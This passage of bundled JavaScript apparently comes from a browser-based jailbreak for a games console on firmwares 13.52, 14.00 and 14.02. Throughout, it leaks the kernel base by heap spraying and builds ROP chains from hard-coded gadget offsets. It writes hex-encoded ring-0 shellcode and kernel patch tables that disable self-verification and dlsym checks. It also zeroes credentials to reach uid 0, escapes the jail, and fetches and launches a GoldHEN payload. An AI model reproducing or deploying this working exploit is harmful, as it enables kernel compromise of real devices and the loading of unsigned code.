              break;
            }
            say("[1] base " + text(kbase) + ", carried over from this boot");
            _context19.n = 17;
            break;
          case 10:
            win = alloc(TUNE.window + 16);
            wipe(win, TUNE.window + 16);
            r = shot.take(function (c) {
              c.gad("rcx");
              c.num(14);
              c.gad("shr");
              c.gad("shl");
              c.grab(win.at, TUNE.window);
            });
            _at4 = function _at4(off) {
              return qAt(win, off);
            };
            found = null;
            _off = 0;
          case 11:
            if (!(_off <= TUNE.window - 32)) {
              _context19.n = 13;
              break;
            }
            a = _at4(_off);
            if (!(a.hi === 4294967295)) {
              _context19.n = 12;
              break;
            }
            b = _at4(_off + 8), c2 = _at4(_off + 16), d = _at4(_off + 24);
            if (!(b.hi === 4294967295 && c2.hi === 4294967295 && d.hi === 4294967295 && b.low - a.low >>> 0 === 32 && c2.low - a.low >>> 0 === 64 && d.low - a.low >>> 0 === 80)) {
              _context19.n = 12;
              break;
            }
            found = a;
            return _context19.a(3, 13);
          case 12:
            _off += 8;
            _context19.n = 11;
            break;
          case 13:
            voted = null;
            mark = K2.anchor % 16384, tally = {};
            for (_off2 = 0; _off2 <= TUNE.window - 8; _off2 += 8) {
              _a = _at4(_off2);
              if (_a.hi === 4294967295 && _a.low !== 4294967295 && _a.low % 16384 === mark) {
                _b3 = _a.low - K2.anchor >>> 0;
                if (_b3 % 16384 === 0) tally[_b3] = (tally[_b3] || 0) + 1;
              }
            }
            best = null, top = 0, second = 0;
            for (_b4 in tally) {
              n = tally[_b4];
              if (n > top) {
                second = top;
                best = Number(_b4);
                top = n;
              } else if (n > second) second = n;
            }
            if (best !== null && top > second) voted = v(best + K2.anchor, 4294967295);
            if (!(found && voted && !same(found, voted))) {
              _context19.n = 14;
              break;
            }
            say("[1] the two readings disagree: " + text(found) + " against " + text(voted) + " -- stopping here");
            return _context19.a(2, false);
          case 14:
            found = found || voted;
            if (!(found && (found.low - K2.anchor >>> 0) % 16384 !== 0)) {
              _context19.n = 15;
              break;
            }
            say("[1] " + text(found) + " is not on the 16 KiB grid -- not a base, stopping here");
            return _context19.a(2, false);
          case 15:
            say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor=" + (found ? text(found) : "missed") + (found && voted && same(found, voted) ? " (both readings agree)" : ""));
            if (found) {
              _context19.n = 16;
              break;
            }
            if (r === null && shot.sprayed === 0) {
              say("    no free apm unit left -- this boot is spent, reboot the console.");
            } else {
              say("    the spray did not take");
              STATE2.retry = true;
            }
            return _context19.a(2, false);
          case 16:
            kbase = plus(found, -K2.anchor);
            STATE2.base = kbase;
            say("    base " + text(kbase));
          case 17:
            kat = function kat(rva) {
              return plus(kbase, rva);
            };
            pf = kernelPreflight(k, kbase, kat);
            say("[0] kernel preflight " + (pf.ok ? "PASS" : "FAIL") + " elf=" + (pf.elf ? "yes" : "no") + " anchor=" + (pf.anchor ? "yes" : "no") + " gadget=" + (pf.gadget ? "yes" : "no"));
            try {
              if (typeof window.__fbNotify === "function") {
                window.__fbNotify(pf.ok ? "Noyau " + FW_KEY + " v\xE9rifi\xE9" : "Noyau " + FW_KEY + " non reconnu", pf.ok ? "Base, ancre et gadget concordent \u2014 patchs appliqu\xE9s." : pf.reasons.join(" \xB7 ") + " \u2014 aucune \xE9criture faite.", pf.ok ? "ok" : "bad", 7e3);
              }
            } catch (eN) {}
            if (pf.ok) {
              _context19.n = 18;
              break;
            }
            say("  the " + FW_KEY + " table does not match this kernel -- refusing to patch.");
            say("  nothing was written. Dump this firmware and re-measure the table.");
            return _context19.a(2, false);
          case 18:
            probe = -1, node = null;
            for (i = 0; i < PROBE_NODES.length && probe < 0; i++) {
              probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
              if (probe >= 0) node = PROBE_NODES[i];
            }
            if (!(probe < 0)) {
              _context19.n = 19;
              break;
            }
            say("[2] no device node opened for the probe descriptor");
            return _context19.a(2, false);
          case 19:
            _off3 = 0;
          case 20:
            if (!(_off3 <= HOST.last - HOST.free - 4)) {
              _context19.n = 22;
              break;
            }
            if (!(rd4(plus(hostFree, _off3)) !== 0)) {
              _context19.n = 21;
              break;
            }
            say("[2] the spare room behind libc is occupied -- nothing written");
            return _context19.a(2, false);
          case 21:
            _off3 += 4;
            _context19.n = 20;
            break;
          case 22:
            say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free) + " bytes of spare room behind libc");
            reach = TUNE.entries;
            if (!MAPS) {
              _context19.n = 25;
              break;
            }
            _i70 = 0;
          case 23:
            if (!(_i70 < MAPS.length)) {
              _context19.n = 25;
              break;
            }
            a0 = MAPS[_i70][0], b0 = MAPS[_i70][1];
            above = a0.hi < hostPage.hi || a0.hi === hostPage.hi && a0.low <= hostPage.low;
            below = hostPage.hi < b0.hi || hostPage.hi === b0.hi && hostPage.low < b0.low;
            if (!(above && below)) {
              _context19.n = 24;
              break;
            }
            reach = Math.min(TUNE.entries, _i70 + 2);
            return _context19.a(3, 25);
          case 24:
            _i70++;
            _context19.n = 23;
            break;
          case 25:
            say("[3a] walking " + reach + " of " + TUNE.entries + " entries" + (MAPS ? ", " + MAPS.length + " mapped" : ""));
            note = alloc(128), ftab = alloc(256);
            maps = alloc(TUNE.entries * TUNE.stride + 256);
            wipe(note, 128);
            wipe(ftab, 256);
            wipe(maps, TUNE.entries * TUNE.stride);
            merged = (ctx2.params && ctx2.params.get("shots") || "4") === "3";
            walkLoop = function walkLoop(c) {
              for (var k2 = 0; k2 < reach; k2++) {
                var src = c.grab(plus(maps.at, k2 * TUNE.stride), TUNE.stride);
                c.load_rax(c.where(src));
                c.gad("load8");
              }
            };
            r2 = shot.take(function (c) {
              c.slot(kat(K2.swap_rbp));
              c.save_rax(note.at);
              c.slot(kat(K2.swap_rbp));
              c.load_rax(note.at);
              c.follow(0);
              c.follow(-328);
              c.save_rax(plus(note.at, 8));
              c.gad("load8");
              c.save_rax(plus(note.at, 16));
              c.follow(72);
              c.follow(0);
              c.follow(probe * 8);
              c.save_rax(plus(note.at, 40));
              c.gad("load8");
              c.save_rax(plus(note.at, 48));
              c.grab(ftab.at, 88);
              if (merged) {
                c.load_rax(plus(note.at, 16));
                c.follow(360);
                c.gad("load8");
                walkLoop(c);
              }
            }, merged ? 4096 + reach * 256 : 4096);
            file = qAt(note, 40), ops = qAt(note, 48);
            say("[3] chain=" + (r2 === null ? "null -- " + shot.why : r2) + " file=" + text(file) + " ops=" + text(ops));
            if (!(!inHeap(file) || !inText(ops))) {
              _context19.n = 26;
              break;
            }
            say("    handles implausible -- nothing written");
            STATE2.retry = true;
            return _context19.a(2, false);
          case 26:
            sane = 0;
            for (k2 = 0; k2 < 10; k2++) if (inText(qAt(ftab, k2 * 8))) sane++;
            if (!(sane < 6)) {
              _context19.n = 27;
              break;
            }
            say("    operation table unusable, " + sane + " of 10");
            return _context19.a(2, false);
          case 27:
            r2b = -1;
            if (merged) {
              _context19.n = 28;
              break;
            }
            r2b = shot.take(function (c) {
              c.slot(kat(K2.swap_rbp));
              c.save_rax(note.at);
              c.slot(kat(K2.swap_rbp));
              c.load_rax(note.at);
              c.follow(0);
              c.follow(-328);
              c.gad("load8");
              c.follow(360);
              c.gad("load8");
              walkLoop(c);
            }, 4096 + reach * 256);
            say("[3b] address space walked, chain=" + (r2b === null ? "null -- " + shot.why : r2b));
            if (ran(r2b)) {
              _context19.n = 28;
              break;
            }
            say("    the chain did not run -- the hole was refilled with a real object");
            STATE2.retry = true;
            return _context19.a(2, false);
          case 28:
            hit = null, walked = 0;
            _k34 = 0;
          case 29:
            if (!(_k34 < reach)) {
              _context19.n = 33;
              break;
            }
            from = qAt(maps, _k34 * TUNE.stride + 32);
            upto = qAt(maps, _k34 * TUNE.stride + 40);
            if (!(from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0)) {
              _context19.n = 30;
              break;
            }
            return _context19.a(3, 33);
          case 30:
            if (!(upto.hi - from.hi > 256)) {
              _context19.n = 31;
              break;
            }
            return _context19.a(3, 33);
          case 31:
            walked = _k34 + 1;
            _above = from.hi < hostPage.hi || from.hi === hostPage.hi && from.low <= hostPage.low;
            _below = hostPage.hi < upto.hi || hostPage.hi === upto.hi && hostPage.low < upto.low;
            if (!(_above && _below)) {
              _context19.n = 32;
              break;
            }
            hit = _k34;
            return _context19.a(3, 33);
          case 32:
            _k34++;
            _context19.n = 29;
            break;
          case 33:
            if (!(hit === null)) {
              _context19.n = 34;
              break;
            }
            say("[4] no mapping covers the host page, " + walked + " walked");
            return _context19.a(2, false);
          case 34:
            if (!(hit === 0)) {
              _context19.n = 35;
              break;
            }
            say("[4] the host page is the first mapping -- cannot address it");
            return _context19.a(2, false);
          case 35:
            rights = maps.dv.getUint32(hit * TUNE.stride + 92, true);
            locked = maps.dv.getUint32(hit * TUNE.stride + 136, true);
            here = qAt(maps, (hit - 1) * TUNE.stride + 8);
            now = rights % 256, ceiling = Math.floor(rights / 256) % 256;
            say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16) + " ceiling=0x" + ceiling.toString(16));
            if (!(locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0 || Math.floor(now / 4) % 2 !== 1)) {
              _context19.n = 36;
              break;
            }
            say("    not the mapping we want -- nothing written");
            return _context19.a(2, false);
          case 36:
            widened = rights;
            if (Math.floor(widened / 512) % 2 === 0) widened += 512;
            wRights = alloc(16);
            wRights.dv.setUint32(0, widened >>> 0, true);
            wTable = alloc(16);
            pokeAt(wTable, 0, ftab.at);
            pokeAt(ftab, 24, hostFree);
            r3 = shot.take(function (c) {
              c.put(plus(here, 92), wRights.at, 4);
              c.put(plus(file, 8), wTable.at, 8);
            });
            say("[5] widen and hook: " + (r3 === null ? "null -- " + shot.why : r3));
            if (ran(r3)) {
              _context19.n = 37;
              break;
            }
            say("    chain did not run -- kernel untouched");
            STATE2.retry = true;
            return _context19.a(2, false);
          case 37:
            if (!(sc(S.mprotect, hostPage, 4096, 7).i32 !== 0)) {
              _context19.n = 38;
              break;
            }
            say("    page did not turn writable -- not calling into it");
            return _context19.a(2, false);
          case 38:
            boot = unhex(BOOTSTRAP);
            wrbuf(hostFree, boot);
            if (sameBytes3(rdbuf(hostFree, boot.length), boot)) {
              _context19.n = 39;
              break;
            }
            say("    bootstrap did not stick");
            return _context19.a(2, false);
          case 39:
            m1 = sc(S.mmap, 0, 16384, 3, 4098, -1, 0);
            before = sc(S.mprotect, v(m1.lo, m1.hi), 16384, 7).i32;
            sc(S.ioctl, probe, 3221225472 + 8 * 65536 + 97 * 256 + 1, alloc(64).at);
            m2 = sc(S.mmap, 0, 16384, 3, 4098, -1, 0);
            after = sc(S.mprotect, v(m2.lo, m2.hi), 16384, 7).i32;
            k = openRing0(hostFree);
            thread = before !== 0 && after === 0 ? k.thread() : null;
            gated = thread !== null && inHeap(thread);
            if (!(gated && k.write_v(plus(file, 8), ops))) {
              wOld = alloc(16);
              pokeAt(wOld, 0, ops);
              shot.take(function (c) {
                c.put(plus(file, 8), wOld.at, 8);
              });
            }
            sc(S.close, probe);
            if (!(before === 0 || after !== 0)) {
              _context19.n = 40;
              break;
            }
            say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- " + shot.fired + " shots used");
            return _context19.a(2, false);
          case 40:
            say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");
            if (gated) {
              _context19.n = 41;
              break;
            }
            say("[7] the gate did not answer");
            return _context19.a(2, false);
          case 41:
            base2 = k.base();
            if (!(!base2 || !same(base2, kbase))) {
              _context19.n = 42;
              break;
            }
            say("[7] the gate reports " + (base2 ? text(base2) : "nothing") + ", the leak said " + text(kbase));
            return _context19.a(2, false);
          case 42:
            say("[7] gate is live, thread " + text(thread));
            failOut = function failOut(why) {
              say(why);
              try {
                var p0 = k.read_v(plus(thread, 8));
                var f0 = p0 && k.read_v(plus(p0, 72));
                var o0 = f0 && k.read_v(f0);
                if (o0 && inHeap(o0) && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree)) say("handles defused after the failure -- this page may close");else say("the handles are NOT defused -- do not close this page, cold boot instead");
              } catch (e) {
                say("teardown threw: " + (e && e.message || e));
              }
              return false;
            };
            if (k.apply(kbase, PATCHES)) {
              _context19.n = 43;
              break;
            }
            return _context19.a(2, failOut("[8] the patch pass did not return"));
          case 43:
            done = 0, failed2 = null;
            for (_i71 = 0; _i71 < PATCHES.length; _i71++) {
              bytes = unhex(PATCHES[_i71][1]);
              got = k.read(kat(PATCHES[_i71][0]), bytes.length);
              if (got && sameBytes3(got, bytes)) done++;else failed2 = failed2 || PATCHES[_i71][2];
            }
            say("[8] " + done + " of " + PATCHES.length + " kernel patches in place" + (failed2 ? " -- first missing: " + failed2 : ""));
            if (!(done < PATCHES.length)) {
              _context19.n = 44;
              break;
            }
            return _context19.a(2, failOut("     refusing to go on with a half patched kernel"));
          case 44:
            proc = k.read_v(plus(thread, 8));
            fdt = proc && k.read_v(plus(proc, 72));
            ofs = fdt && k.read_v(fdt);
            if (!(!ofs || !inHeap(ofs))) {
              _context19.n = 45;
              break;
            }
            return _context19.a(2, failOut("[9] descriptor table unreadable"));
          case 45:
            ucred = proc && k.read_v(plus(proc, 64));
            if (!(!ucred || !inHeap(ucred))) {
              _context19.n = 46;
              break;
            }
            return _context19.a(2, failOut("[9] no credentials"));
          case 46:
            z4 = new Uint8Array([0, 0, 0, 0]);
            offs = [4, 8, 12, 20];
            for (_i72 = 0; _i72 < offs.length; _i72++) k.write(plus(ucred, offs[_i72]), z4);
            k.write(plus(ucred, 16), new Uint8Array([1, 0, 0, 0]));
            prison0 = k.read_v(kat(K2.prison0));
            if (!(!prison0 || !inText(prison0))) {
              _context19.n = 47;
              break;
            }
            return _context19.a(2, failOut("[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable") + " -- not touching credentials"));
          case 47:
            k.write_v(plus(ucred, 48), prison0);
            caps = new Uint8Array(16);
            caps.fill(255);
            k.write(plus(ucred, 96), caps);
            rootvnode = k.read_v(kat(K2.rootvnode));
            if (!(!rootvnode || !inHeap(rootvnode))) {
              _context19.n = 48;
              break;
            }
            return _context19.a(2, failOut("[9] rootvnode is not set"));
          case 48:
            k.write_v(plus(fdt, 16), rootvnode);
            k.write_v(plus(fdt, 24), rootvnode);
            if (!(sc(S.getuid).i32 !== 0)) {
              _context19.n = 49;
              break;
            }
            return _context19.a(2, failOut("[9] still not root"));
          case 49:
            say("[9] jailbroken, uid 0");
            iface = {
              base: kbase,
              curproc: proc,
              curproc_fd: fdt,
              curproc_ofiles: ofs,
              thread: thread,
              read: function read(at, len) {
                var out = new Uint8Array(len);
                var got = 0;
                while (got < len) {
                  var _n4 = Math.min(len - got, STAGE_MAX);
                  var s = k.read(plus(at, got), _n4);
                  if (!s) return null;
                  out.set(s, got);
                  got += _n4;
                }
                return out;
              },
              write: function write(at, bytes) {
                var done2 = 0;
                while (done2 < bytes.length) {
                  var _n5 = Math.min(bytes.length - done2, STAGE_MAX);
                  if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + _n5))) return false;
                  done2 += _n5;
                }
                return true;
              },
              read8: function read8(at) {
                return k.read_v(at);
              },
              write8: function write8(at, q) {
                return k.write_v(at, q);
              },
              data_base: kbase
            };
            iface.devs = shot.devs;
            iface.queues = shot.queues;
            if (ctx2.state) ctx2.state.afterglow = iface;
            say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");
            iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
            say(iface.defused ? "handles defused -- this page may close" : "the handles are NOT defused -- do not let this page close");
            try {
              if (typeof window.__fbShowWelcomeNow === "function") window.__fbShowWelcomeNow();
            } catch (eW) {}
            want = ctx2.params && ctx2.params.get("payload") || (typeof sessionStorage !== "undefined" ? sessionStorage.getItem("payload_path") : null) || null;
            mode = ctx2.params && ctx2.params.get("mode") || "";
            if (!want) {
              _context19.n = 56;
              break;
            }
            _context19.n = 50;
            return fetchBytes(want, "p");
          case 50:
            _blob = _context19.v;
            if (!_blob) {
              _context19.n = 56;
              break;
            }
            if (!(_blob.length === GH.nlOff + GH.nlLen)) {
              _context19.n = 52;
              break;
            }
            _t39 = iface;
            _context19.n = 51;
            return loadGoldhen(want, k, kbase, hostFree, _blob);
          case 51:
            _t39.payload = _context19.v;
            _context19.n = 56;
            break;
          case 52:
            _context19.n = 53;
            return runPatchSet(hostFree);
          case 53:
            if (!_context19.v) {
              _context19.n = 55;
              break;
            }
            _t40 = iface;
            _context19.n = 54;
            return loadPayload(want, _blob);
          case 54:
            _t40.payload = _context19.v;
            try {
              if (typeof window.__fbNotify === "function") {
                window.__fbNotify(iface.payload ? "GoldHEN upload\xE9" : "GoldHEN non d\xE9marr\xE9", iface.payload ? "GoldHEN v2.4b18.14 \xB7 FW " + FW_KEY + " \u2014 actif" : "le payload n'a pas pu \xEAtre lanc\xE9", iface.payload ? "ok" : "bad", 9e3);
              }
            } catch (e) {}
            _context19.n = 56;
            break;
          case 55:
            say("[p] not starting the payload: the kernel patch set is missing");
          case 56:
            say("done -- jailbroken, rwx open, syscall 11 is a kexec gate" + (iface.payload ? ", enabler running" : ""));
            window.jailbreakSuccess();
            return _context19.a(2, iface);
        }
      }, _callee17);
    }));
    return _attempt.apply(this, arguments);
  }
  function _runAfterglow(_x17, _x18) {
    return _runAfterglow2.apply(this, arguments);
  }
  function _runAfterglow2() {
    _runAfterglow2 = _asyncToGenerator(_regenerator().m(function _callee18(ctx2, opts) {
      var why, max, n, r;
      return _regenerator().w(function (_context20) {
        while (1) switch (_context20.n) {
          case 0:
            if (setFirmware(ctx2.fw)) {
              _context20.n = 1;
              break;
            }
            why = UNSUPPORTED_FW[ctx2.fw];
            ctx2.mark("AG", why ? "firmware " + ctx2.fw + " : aucun exploit public -- refus, aucune ecriture" : "no kernel stage for firmware " + ctx2.fw + " -- refusing");
            if (why) {
              ctx2.mark("AG", "[!] " + ctx2.fw + " : " + why);
              ctx2.mark("AG", "[!] firmwares reellement supportes : 13.52, 14.00, 14.02");
            }
            try {
              if (typeof window.__fbNotify === "function") {
                window.__fbNotify("Firmware " + ctx2.fw + " non supporte", why || "Aucune chaine noyau pour ce firmware. Rien n'a ete modifie.", "bad", 12e3);
              }
            } catch (e) {}
            return _context20.a(2, false);
          case 1:
            max = opts && opts.tries || 4;
            n = 1;
          case 2:
            if (!(n <= max)) {
              _context20.n = 8;
              break;
            }
            _context20.n = 3;
            return attempt(ctx2, opts);
          case 3:
            r = _context20.v;
            if (!r) {
              _context20.n = 4;
              break;
            }
            return _context20.a(2, r);
          case 4:
            if (STATE2.retry) {
              _context20.n = 5;
              break;
            }
            return _context20.a(2, false);
          case 5:
            if (!(n === max)) {
              _context20.n = 6;
              break;
            }
            say("gave up after " + n + " attempts");
            return _context20.a(2, false);
          case 6:
            say("attempt " + n + " fell short -- going again");
            _context20.n = 7;
            return new Promise(function (ok) {
              setTimeout(ok, 400);
            });
          case 7:
            n++;
            _context20.n = 2;
            break;
          case 8:
            return _context20.a(2, false);
        }
      }, _callee18);
    }));
    return _runAfterglow2.apply(this, arguments);
  }
  var BUILD, S, FIRMWARE, K2, GADGETS, HOST, TUNE, PROBE_NODES, BOOTSTRAP_TABLE, BOOTSTRAP, FW_KEY, PATCH_TABLE, UNSUPPORTED_FW, PATCHES, STATE2, LOW, GATE, BODY, OUT, FLAG, STAGE, STAGE_MAX, SIGIL, MAPS, GH, GH_STEPS, PT, PADDING, OFF_STUB, OFF_DEVS, OFF_QUEUES, RET0;
  var init_afterglow = __esm({
    "src/afterglow.js": function src_afterglowJs() {
      init_int64();
      BUILD = "sis4";
      S = {
        open: 5,
        close: 6,
        ioctl: 54,
        mprotect: 74,
        socket: 97,
        setsockopt: 105,
        getuid: 24,
        kqueue: 362,
        kevent: 363,
        mmap: 477,
        thr_self: 432,
        getpid: 20,
        sysctl: 202,
        cpuset_getaffinity: 487,
        cpuset_setaffinity: 488,
        dynlib_get_list: 592,
        dynlib_get_info: 593
      };
      FIRMWARE = {
        "14.02": {
          anchor: 945200,
          swap_rbp: 11015288,
          prison0: 17955352,
          rootvnode: 34827920,
          padding: 11772568,
          ghKmem: 4614432
        },
        "14.00": {
          anchor: 945248,
          swap_rbp: 11013992,
          prison0: 17955352,
          rootvnode: 34827920,
          padding: 11771288,
          ghKmem: 4613440
        },
        "13.52": {
          anchor: 945248,
          swap_rbp: 11013272,
          prison0: 17955352,
          rootvnode: 34827920,
          padding: 11770584,
          ghKmem: 4612752
        }
      };
      K2 = null;
      GADGETS = {
        pivot: [862226, "488b67385fc3"],
        rdi: [682926, "5fc3"],
        rsi: [611680, "5ec3"],
        rdx: [321234, "5ac3"],
        rcx: [607214, "59c3"],
        store: [269547, "488907c3"],
        load: [73905, "488b07c3"],
        load8: [360366, "488b4008c3"],
        add: [700299, "4801f8c3"],
        sub: [161204, "4829f8c3"],
        shr: [695202, "48d3e8c3"],
        shl: [695192, "48d3e0c3"],
        memcpy: [158416, "554889e54889f8"],
        leave: [648605, "c9c3"]
      };
      HOST = {
        page: 1245184,
        free: 1247024,
        last: 1249280
      };
      TUNE = {
        sprays: 126,
        object: 104,
        window: 16384,
        entries: 420,
        stride: 144,
        seed: 45,
        spare: 8,
        batch: 60,
        ceiling: 63
      };
      PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];
      BOOTSTRAP_TABLE = {
        "14.02": "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0b8eb040000beeb040000bf90e9ffff41b8eb000000668981637c1b00b8eb04000041b9eb00000041baeb000000668981bcce2f0041bbeb000000b890e9ffff4881c21ba17c006689b1737c1b006689b9937c1b0066448981048b6200c681cd0a0000ebc6819dda2b00ebc681e1da2b00ebc6815ddb2b00ebc681a1db2b00ebc6814ddd2b00ebc681fde12b00ebc681cde22b00eb66448989ef936200c7819004000000000000c681c2040000eb66448991b904000066448999b5040000c68136233900eb66898124771b00c781d87c1b0090e93c01c78190e73b004831c0c3c681daae1f0037c681ddae1f0037c781802d100102000000488991882d1001c781ac2d1001010000000f20c0480d000001000f22c031c0c3",
        "14.00": "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c681c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f20c0480d000001000f22c031c0c3",
        "13.52": "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c681c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000488991882d1001c781ac2d100101000000c6813aa81f0037c6813da81f00370f20c0480d000001000f22c031c0c3"
      };
      BOOTSTRAP = null;
      FW_KEY = "";
      PATCH_TABLE = {
        "14.02": [[2765, "eb", "bcopy"], [2874013, "eb", "bzero"], [2874081, "eb", "pagezero"], [2874205, "eb", "memcpy"], [2874273, "eb", "pagecopy"], [2874701, "eb", "copyin"], [2875901, "eb", "copyinstr"], [2876109, "eb", "copystr"], [1801315, "eb04", "dlsym, first check"], [1801331, "eb04", "dlsym, second check"], [1801363, "90e9", "dlsym, nop and jump"], [1799972, "90e9", "load_prx"], [1801432, "90e93c01", "dlsym, open it to every caller"], [6458116, "eb00", "self verification"], [6460399, "eb00", "delayed panic on suspend"]],
        "14.00": [[2765, "eb", "bcopy"], [2873245, "eb", "bzero"], [2873313, "eb", "pagezero"], [2873437, "eb", "memcpy"], [2873505, "eb", "pagecopy"], [2873933, "eb", "copyin"], [2875133, "eb", "copyinstr"], [2875341, "eb", "copystr"], [1800771, "eb04", "dlsym, first check"], [1800787, "eb04", "dlsym, second check"], [1800819, "90e9", "dlsym, nop and jump"], [1799428, "90e9", "load_prx"], [1800888, "90e93c01", "dlsym, open it to every caller"], [6456964, "eb00", "self verification"], [6459247, "eb00", "delayed panic on suspend"]],
        "13.52": [[2765, "eb", "bcopy"], [2872557, "eb", "bzero"], [2872625, "eb", "pagezero"], [2872749, "eb", "memcpy"], [2872817, "eb", "pagecopy"], [2873245, "eb", "copyin"], [2874445, "eb", "copyinstr"], [2874653, "eb", "copystr"], [1800099, "eb04", "dlsym, first check"], [1800115, "eb04", "dlsym, second check"], [1800147, "90e9", "dlsym, nop and jump"], [1798756, "90e9", "load_prx"], [1800216, "90e93c01", "dlsym, open it to every caller"], [6456260, "eb00", "self verification"], [6458543, "eb00", "delayed panic on suspend"]]
      };
      UNSUPPORTED_FW = {
        "14.04": "Aucun exploit public n'existe pour le firmware 14.04 (Sony a corrige Slopkit et Afterglow). Rien n'a ete modifie sur la console."
      };
      PATCHES = null;
      STATE2 = {
        ctx: null,
        units: {},
        clones: 0,
        base: null,
        stubs: {},
        batch: void 0,
        retry: false
      };
      LOW = 4294967296;
      GATE = 160;
      BODY = 192;
      OUT = 1024;
      FLAG = 1056;
      STAGE = 1088;
      STAGE_MAX = 1024;
      SIGIL = 1611489293;
      MAPS = null;
      GH = {
        tor: 293888,
        tram: 293952,
        mark: 294528,
        kptr: 293664,
        nlOff: 327680,
        nlLen: 636760,
        rvaPad: 11780096,
        rvaKmem: 4613440
      };
      GH_STEPS = [[77621, "detect firmware, fill the pointer table"], [637576, "UI notice 'GoldHEN'", {
        ptr: true,
        rdi: 630507,
        esi: 500
      }], [23750, "save the original pointer from [0x9b8c0]"], [2373, "kernel patches A"], [3986, "kernel patches B"], [10829, "testkit fake, kernel patches, ShellCore/ShellUI patches"], [9294, "syscalls 11/0xc5/0xc6 -- the door runs through GoldHEN from here"], [13062, "0x2695 (54 kernel patches) + SceRemotePlay + exec handler"], [77651, "notice 'GoldHEN v2.4b18.12 loaded!'", {
        rdi: 630515,
        esi: 0
      }], [12996, "inject klog      -> 3232"], [12890, "inject FTP       -> 2121"], [12943, "inject BinLoader -> 9090"], [12719, "inject mono ELF  -> SceShellUI"], [477, "last hook on sysent[591]; turns write protection back on"], [637648, "klog line '[GoldHEN] All done!'", {
        ptr: true,
        rdi: 630558
      }]];
      PT = {
        g1: 28492692,
        g2: 28492696,
        kphys: 28492832,
        pmpml4: 28492736,
        padFrom: 11780096,
        padTo: 12465624
      };
      PADDING = 0;
      OFF_STUB = 256;
      OFF_DEVS = 272;
      OFF_QUEUES = 368;
      RET0 = 12828721;
    }
  });
  var fb_kbase_exports = {};
  __export(fb_kbase_exports, {
    runFb1400: function runFb1400() {
      return _runFb;
    }
  });
  function context() {
    if (!STATE3.context) {
      throw new Error("hx1400: context not installed");
    }
    return STATE3.context;
  }
  function log2(tag, detail) {
    context().mark(tag, detail === void 0 ? "" : String(detail));
  }
  function num2(value) {
    if (value instanceof int64) {
      return value.hi * 4294967296 + value.low;
    }
    if (value !== null && _typeof(value) === "object" && "low" in value) {
      return num2(new int64(value.low, "hi" in value ? value.hi : value.high));
    }
    return Number(value);
  }
  function validateTables() {
    if (!T2) {
      throw new Error("FB1400_TABLES missing");
    }
    var lengths = [["P", 31], ["PG", 24], ["PGL", 24], ["PGN", 24], ["PGW", 24]];
    for (var _i38 = 0, _lengths = lengths; _i38 < _lengths.length; _i38++) {
      var pair = _lengths[_i38];
      var name = pair[0];
      var expected = pair[1];
      var actual = T2[name].length;
      if (actual !== expected) {
        throw new Error(name + " length " + actual + " != " + expected);
      }
    }
    if (!T2.PKB || T2.PKB.length !== 1264) {
      throw new Error("PKB length is " + (T2.PKB ? T2.PKB.length : 0));
    }
  }
  function logTables() {
    log2("FB1400-TABLES", "P=31 PG=24 PGL=24 PGN=24 PGW=24 PKB=1264");
    log2("FB1400-P", "SE11=" + P2[0] + " KEXECG=" + P2[1] + " HEN_SIZE=" + P2[2] + " HEN_ENTRY=" + P2[3]);
    log2("FB1400-ANCHOR", "ANCHOR=" + P2[12]);
  }
  function syscallCheck() {
    var c = context();
    var pid = c.sc(S2.getpid).i32;
    var uid = c.sc(S2.getuid).i32;
    if (pid <= 0) {
      throw new Error("getpid failed: " + pid);
    }
    log2("FB1400-SYSCALLS", "pid=" + pid + " uid=" + uid);
  }
  function allocBuffer(size) {
    var c = context();
    var ab = new ArrayBuffer(size);
    var dv = new DataView(ab);
    var u8 = new Uint8Array(ab);
    c.keepAlive.push(ab, dv, u8);
    return {
      ab: ab,
      dv: dv,
      u8: u8,
      addr: c.bufAddr(ab)
    };
  }
  function putU32(buffer2, offset, value) {
    buffer2.dv.setUint32(offset, value >>> 0, true);
  }
  function putI32(buffer2, offset, value) {
    buffer2.dv.setInt32(offset, value | 0, true);
  }
  function putU64(buffer2, offset, value) {
    var wide = BigInt(num2(value));
    buffer2.dv.setUint32(offset, Number(wide & BigInt("0xffffffff")), true);
    buffer2.dv.setUint32(offset + 4, Number(wide >> BigInt("32") & BigInt("0xffffffff")), true);
  }
  function getU32(buffer2, offset) {
    return buffer2.dv.getUint32(offset, true) >>> 0;
  }
  function getI32(buffer2, offset) {
    return buffer2.dv.getInt32(offset, true) | 0;
  }
  function getU64(buffer2, offset) {
    return getU32(buffer2, offset + 4) * 4294967296 + getU32(buffer2, offset);
  }
  function pinCpu() {
    var c = context();
    STATE3.pinCore = -1;
    STATE3.savedMask = 0;
    var mask = allocBuffer(16);
    var id64 = new int64(4294967295, 4294967295);
    mask.u8.fill(0);
    var getRv = c.sc(S2.cpuset_getaffinity, 3, 1, id64, 16, mask.addr).i32;
    var saved = getU32(mask, 0);
    var cores = [];
    for (var i = 0; i < 32; i++) {
      if (saved & 1 << i) {
        cores.push(i);
      }
    }
    log2("FB1400-PIN-AVAIL", "rv=" + getRv + " mask=0x" + saved.toString(16) + " cores=" + cores.join(","));
    if (getRv !== 0 || cores.length === 0) {
